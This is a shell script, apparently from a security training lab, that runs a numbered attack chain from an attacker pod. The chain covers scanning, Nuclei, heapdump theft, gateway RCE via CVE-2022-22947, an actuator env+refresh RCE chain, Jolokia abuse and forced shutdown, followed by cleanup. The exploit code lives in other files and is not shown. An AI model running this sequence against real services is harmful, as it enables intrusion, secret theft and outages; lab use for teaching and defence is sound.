#!/bin/sh
# 문서의 1~5단계를 공격자 순서대로 실행한다 (attacker 파드 안, scripts/deploy.sh 뒤).
#
#   01 탐색(경로 대량 요청) → 02 탐색(Nuclei) → 03 정보수집 → 04 탈취(heapdump)
#   → 05 RCE(CVE-2022-22947) → 06 내부 서비스 호출 → 07 RCE 체인(env+refresh)
#   → 08 jolokia/loggers/shutdown → 90 남은 라우트 정리
#
# 07 은 회원 서비스의 Eureka 등록을 잠시 끊는다. 그 뒤에 올 단계가 영향을 받지 않도록 06 뒤에 둔다.
# 08 의 shutdown 으로 회원 서비스 파드가 재시작된 뒤 정상화를 기다린다.
#
# 사용: sh run_all.sh
set -eu
cd /attack

python3 01_scan.py
sh 02_nuclei.sh
python3 03_recon.py
python3 04_heapdump.py
python3 05_rce_gateway.py
python3 06_internal_service.py
python3 07_rce_env_chain.py
python3 08_jolokia_loggers_shutdown.py --shutdown
python3 - <<'EOF'
import labhttp as L
print("member healthy after shutdown:", L.wait_healthy("module-svc-member/actuator/health", timeout=300))
EOF
python3 90_cleanup_routes.py
